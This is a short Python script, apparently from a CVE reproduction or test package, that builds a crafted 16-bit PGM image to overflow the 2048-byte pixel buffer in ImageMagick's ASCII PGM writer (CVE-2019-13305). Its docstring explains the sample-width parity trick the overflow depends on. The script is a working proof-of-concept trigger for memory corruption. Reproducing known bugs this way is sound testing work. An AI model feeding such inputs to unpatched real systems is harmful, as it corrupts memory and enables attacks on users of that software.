#!/usr/bin/env python3
"""Write the crafted PGM input that overflows case '2' of WritePNMImage.

Usage: python3 pnmwrite_make_input.py OUTDIR

Writes OUTDIR/pgm_overflow.pgm, a binary 16-bit PGM (P5) whose single row
drives the ASCII PGM write loop (case '2', coders/pnm.c:1827) off the end
of its 2048-byte `pixels` buffer on the unpatched build.

The base loop copies "%u " of each sample with strncpy and checks capacity
only afterwards.  A run of value-0 samples ("0 ", two bytes) advances the
cursor by two from an even offset, so it can never land on the odd offset
where a following six-byte "65535 " would overrun; one value-10 sample
("10 ", three bytes) shifts the parity so the cursor reaches offset 2043,
and the next sample, 65535, makes strncpy write six bytes from 2043 and
overflow.  This is why natural grayscale images, whose sample widths move
in lockstep, were not observed overflowing the PGM loop.

Topic prefix pnmwrite_ is unique to imagemagick.cve-2019-13305.
"""
import struct
import sys
from pathlib import Path

W, H = 1040, 1


def main():
    out = Path(sys.argv[1]) / "pgm_overflow.pgm"
    vals = [0] * W
    # offset after 1018 zero samples (2 bytes each) is 2036
    vals[1018] = 10      # "10 " (3 bytes) -> offset 2039 (odd)
    vals[1019] = 0       # -> 2041
    vals[1020] = 0       # -> 2043
    vals[1021] = 65535   # strncpy "65535 " from 2043 overflows pixels[2048]
    data = b"P5\n%d %d\n65535\n" % (W, H)
    for v in vals:
        data += struct.pack(">H", v)
    out.write_bytes(data)
    print("wrote", out, len(data), "bytes")


if __name__ == "__main__":
    main()
